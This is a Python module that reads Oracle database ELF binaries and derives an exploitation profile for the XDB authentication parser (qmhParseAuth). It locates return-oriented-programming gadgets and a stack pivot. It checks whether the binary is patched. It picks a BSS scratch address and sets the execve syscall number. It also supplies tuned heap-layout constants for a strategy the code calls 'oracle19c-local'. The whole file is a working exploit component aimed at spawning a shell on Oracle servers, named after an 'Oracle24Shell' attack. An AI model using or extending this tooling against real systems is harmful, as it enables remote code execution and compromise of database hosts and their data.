#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Oracle XDB ELF64 profile derivation."""
from __future__ import annotations
import json, mmap, os, re, struct
from typing import Any, Dict, Optional

ORACLE_XDB_GADGET_PATTERNS = {
    "pop_rdi": b"\x5f\xc3", "pop_rsi": b"\x5e\xc3", "pop_rdx": b"\x5a\xc3",
    "pop_rcx": b"\x59\xc3", "pop_rax": b"\x58\xc3",
    "mov_ptr_rdi_rcx": b"\x48\x89\x0f\xc3", "syscall": b"\x0f\x05",
    "pivot": b"\x50\x5c\xc3",
    "stack_skip": b"\x48\x81\xc4\x80\x00\x00\x00\x5d\xc3",
}
ORACLE_QMH_PARSE_AUTH_PATCH_SIG = b"\x48\x3d\xff\xff\x00\x00\x0f\x87"
ORACLE24SHELL_DEFAULT_CRED_LEN = 0x33EC

class ELFImage:
    """Minimal ELF64 reader: section/program headers, .symtab, pattern scan."""

    def __init__(self, path):
        self._f = open(path, "rb")
        self.data = mmap.mmap(self._f.fileno(), 0, access=mmap.ACCESS_READ)
        d = self.data[:0x40]
        if d[:4] != b"\x7fELF":
            raise ValueError("not an ELF file: %s" % path)
        if d[4] != 2 or d[5] != 1:
            raise ValueError("need a 64-bit little-endian ELF")
        self.e_phoff = struct.unpack_from("<Q", d, 0x20)[0]
        self.e_shoff = struct.unpack_from("<Q", d, 0x28)[0]
        self.e_phentsize = struct.unpack_from("<H", d, 0x36)[0]
        self.e_phnum = struct.unpack_from("<H", d, 0x38)[0]
        self.e_shentsize = struct.unpack_from("<H", d, 0x3A)[0]
        self.e_shnum = struct.unpack_from("<H", d, 0x3C)[0]
        self.e_shstrndx = struct.unpack_from("<H", d, 0x3E)[0]

        self.secs = []
        shstr = self._section(self.e_shstrndx)
        strtab = self.data[shstr[4]:shstr[4] + shstr[5]]
        for i in range(self.e_shnum):
            sh = self._section(i)
            end = strtab.find(b"\x00", sh[0])
            name = strtab[sh[0]:end].decode("latin-1")
            self.secs.append({
                "name": name, "type": sh[1], "flags": sh[2], "addr": sh[3],
                "off": sh[4], "size": sh[5], "link": sh[6], "entsize": sh[9],
            })

        self.loads = []
        for i in range(self.e_phnum):
            p = struct.unpack_from("<IIQQQQQQ", self.data,
                                   self.e_phoff + i * self.e_phentsize)
            if p[0] == 1:
                self.loads.append({
                    "flags": p[1], "off": p[2], "va": p[3],
                    "filesz": p[5], "memsz": p[6],
                })

    def _section(self, i):
        o = self.e_shoff + i * self.e_shentsize
        return struct.unpack_from("<IIQQQQIIQQ", self.data, o)

    def find_symbols(self, names):
        symsec = [s for s in self.secs if s["type"] == 2]
        if not symsec:
            return {}
        symtab = symsec[0]
        strsec = self.secs[symtab["link"]]
        strblob = self.data[strsec["off"]:strsec["off"] + strsec["size"]]
        want = {n.encode() for n in names}
        ent = symtab["entsize"] or 24
        count = symtab["size"] // ent
        out = {}
        for i in range(count):
            e = symtab["off"] + i * ent
            st_name = struct.unpack_from("<I", self.data, e)[0]
            if not st_name:
                continue
            end = strblob.find(b"\x00", st_name)
            nm = strblob[st_name:end]
            if nm in want:
                st_value, st_size = struct.unpack_from("<QQ", self.data, e + 8)
                out[nm.decode()] = (st_value, st_size)
        return out

    def _exec_ranges(self):
        return [(l["va"], l["off"], l["filesz"]) for l in self.loads
                if (l["flags"] & 1) and (l["flags"] & 4)]

    def find_pattern(self, pat, limit=1):
        out = []
        for va, off, filesz in self._exec_ranges():
            i = self.data.find(pat, off, off + filesz)
            while i != -1 and len(out) < limit:
                out.append(va + (i - off))
                i = self.data.find(pat, i + 1, off + filesz)
        return out

    def read_at(self, va, size):
        for l in self.loads:
            if l["va"] <= va < l["va"] + l["filesz"]:
                o = l["off"] + (va - l["va"])
                return self.data[o:o + size]
        return b""

    def bss_scratch(self):
        for s in self.secs:
            if s["name"] == ".bss":
                end = s["addr"] + s["size"]
                return (end - 0x1000) & ~0xFF
        return None


def derive_oracle_xdb_profile(path, version=None, cred_len=None):
    """Derive a build profile (gadget addresses, BSS scratch) from an Oracle binary."""
    e = ELFImage(path)
    syms = e.find_symbols(["qmhParseAuth", "qmh_error", "qmhProcessRequestData", "qmemNextBuf"])
    if "qmhParseAuth" not in syms:
        raise ValueError("qmhParseAuth symbol not found - not an Oracle 19+ XDB binary?")

    blob = e.read_at(syms["qmhParseAuth"][0], syms["qmhParseAuth"][1])
    patched = ORACLE_QMH_PARSE_AUTH_PATCH_SIG in blob

    if version is None:
        m = re.search(rb"RDBMS_(\d+(?:\.\d+){4})", e.data)
        if m:
            version = m.group(1).decode()

    gadgets = {}
    for name, pat in ORACLE_XDB_GADGET_PATTERNS.items():
        hits = e.find_pattern(pat, limit=1)
        if not hits:
            raise ValueError("gadget pattern not found: %s" % name)
        gadgets[name] = hits[0]

    bss = e.bss_scratch()
    if bss is None:
        raise ValueError("no .bss section found")

    is_19c = bool(version and version.startswith("19."))
    if cred_len is None:
        cred_len = 0x3958 if is_19c else ORACLE24SHELL_DEFAULT_CRED_LEN

    profile = {
        "version": version,
        "arch": "x86_64-linux",
        "patched": patched,
        "symbols": {k: v[0] for k, v in syms.items()},
        "gadgets": gadgets,
        "bss": bss,
        "cred_len": cred_len,
        "syscall_nr": 59,
    }
    if is_19c:
        profile.update({
            "strategy": "oracle19c-local",
            "setup_cred_len": 0x3548,
            "header_value_len": 1168,
            "phase_probe_e": 2080,
            "phase_advance": 11,
            "phase_advance_e": [
                -14368, -343315296, -6112, -14368, -343298384,
                -8184, -6112, -343306840, -6112, -14368,
                -343306840,
            ],
            "scan_lo": 0x0EB000000,
            "scan_hi": 0x136000000,
        })
    return profile


def load_oracle_xdb_profile(spec, builtins=None):
    """Load profile JSON from disk or a version id from ``builtins``."""
    if os.path.isfile(spec):
        with open(spec) as f:
            return json.load(f)
    return (builtins or {}).get(spec)


class OracleXdbBinary:
    """Mixin: ELF-derived Oracle XDB heap/ROP build profiles."""

    def oracle_derive_xdb_profile(self, path, version=None, cred_len=None):
        return derive_oracle_xdb_profile(path, version=version, cred_len=cred_len)

    def oracle_load_xdb_profile(self, spec, builtins=None):
        return load_oracle_xdb_profile(spec, builtins=builtins)


